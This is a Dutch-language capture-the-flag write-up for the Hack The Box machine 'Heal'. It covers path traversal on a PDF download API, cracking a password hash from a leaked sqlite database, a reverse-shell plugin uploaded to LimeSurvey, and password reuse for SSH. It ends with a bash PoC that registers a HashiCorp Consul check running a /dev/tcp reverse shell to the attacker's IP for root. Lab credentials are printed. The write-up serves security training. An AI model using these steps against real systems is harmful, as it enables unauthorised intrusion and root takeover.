#import "/template.typ": article

#document(
  "/writeups/heal.html",
  title: "Heal",
  date: datetime(year: 2024, month: 3, day: 28),
  keywords: ("linux", "medium"),
)[
  #show: article

  Op het eerste gezicht zie ik een login pagina gemaakt met React. Vanuit React
  kan ik ook gelijk wat extra routes uit de code halen. Namelijk:

  - heal.htb/survey
  - heal.htb/profile
  - heal.htb/resume

  Met `heal.htb/survey` linkt door naar een `take-survey` subdomein waar
  `limesurvey` als software op draait. Met een beetje zoeken vind ik hier ook de
  eerste username.

  ```
  ralph@heal.htb
  ```

  Op de survey pagina staat ook een admin login maar eigenlijk kom ik hier niet
  verder. Terug focussen op de hoofdpagina.

  = Api.heal.htb

  Na het aanmaken van een account zie ik ook calls naar `api.heal.htb`. Met een
  download voor gegenereerde PDF's. Mogelijk dat hier ook LFI-achtige exploits
  gedaan kunnen worden. En zoals verwacht, hier zit een LFI want met
  `../../../../etc/passwd` krijg ik netjes etc/passwd terug.

  Uit `/etc/passwd` haal ik ook gelijk de volgende username, namelijk `ron`.
  Daarnaast bevestiging dit ook dat `ralph` een user op het systeem is.

  Ik kan niet de files vinden voor de survey pagina maar wat wel opvalt is dat
  de `www-data` user (wat ik vermoed degene is die de services draait) bij de
  folder van `ralph` mag.

  = Ruby

  Het voelt alsof iemand vroeg _"welke backend taal gebruik je"_ en dat het
  antwoord was _"ja"_. We hebben een survey tool op PHP, een main page die met
  express (NodeJs) draait en de API is weer ruby. Maar, het voordeel van ruby is
  wel dat alles maar dan ook alles vaststaat qua file en folder structuur. En
  dus makkelijk via LFI op te halen is.

  Zo ook de `config/database.yml`. Hiermee krijg ik de locatie van de database
  bestanden, wat sqlite3 is en deze zijn op te halen. Eenmaal opgehaald kan ik
  in de database kijken naar mogelijke users en hier vind ik een `ralph` user
  met een password hash. Kraken met hashcat geeft me de volgende credentials:

  ```
  ralph:147258369
  ```

  Met deze info kan ik op het admin panel inloggen van de survey tool.

  = POC

  Op het admin panel van de survey tool is het mogelijk om plugins te uploaden.
  Een kleine plugin met daarin een revshell later en ik heb een shell te pakken
  op de server.

  Rondkijkend op de server vind ik in `config.php` een connection string voor
  Postgres met de volgende data:

  ```
  pgsql:host=localhost;port=5432;user=db_user;password=AdmiDi0_pA$$w0rd;dbname=survey;
  ```

  In de database zelf is weer de `ralph` user te vinden met hetzelfde
  wachtwoord. Interessanter is dat het wachtwoord voor de database ook voor de
  `ron` user wordt gebruikt. Dit is ook met SSH te gebruiken.

  = PrivEsc

  Ron gebruiker geeft niet extra mogelijkheden. Maar wat we wel leren is dat er
  op poort 8500 een hashicorp consul service draait. Met een SSH port forward
  kunnen we hier bij.

  Met consul is het mogelijk om nieuwe agents toe te voegen waarbij er gelijk
  een `check` argument is om te valideren of de service draait. Hierin kan
  natuurlijk een revshell staan en met de volgende POC heb ik een root shell te
  pakken:

  ```bash
  #!/bin/bash

  curl -X PUT 'http://localhost:8500/v1/agent/service/register' \
      --data-raw '{"Address": "127.0.0.1", "check": { "Args": ["/bin/bash", "-c", "bash -i >& /dev/tcp/10.10.16.17/9001 0>&1"], "interval": "10s", "timeout": "3600s"}, "ID": "freckles", "Name": "freckles", "Port": 80}' \
      -v
  ```
]
